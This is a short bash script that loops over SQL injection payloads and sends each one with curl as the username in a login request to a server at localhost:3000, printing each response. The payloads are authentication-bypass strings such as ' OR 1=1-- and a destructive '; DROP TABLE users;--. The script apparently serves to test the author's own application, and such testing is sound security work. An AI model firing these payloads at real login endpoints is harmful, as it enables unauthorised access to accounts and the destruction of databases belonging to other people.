#!/bin/bash
URL="http://localhost:3000/login"

payloads=(
  "' OR '1'='1"
  "' OR 1=1--"
  "\" OR \"\"=\""
  "'; DROP TABLE users;--"
)

for p in "${payloads[@]}"; do
  echo "Payload: $p"
  curl -s -X POST "$URL" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$p\",\"password\":\"anything\"}"
  echo -e "\n---------------------------\n"
done
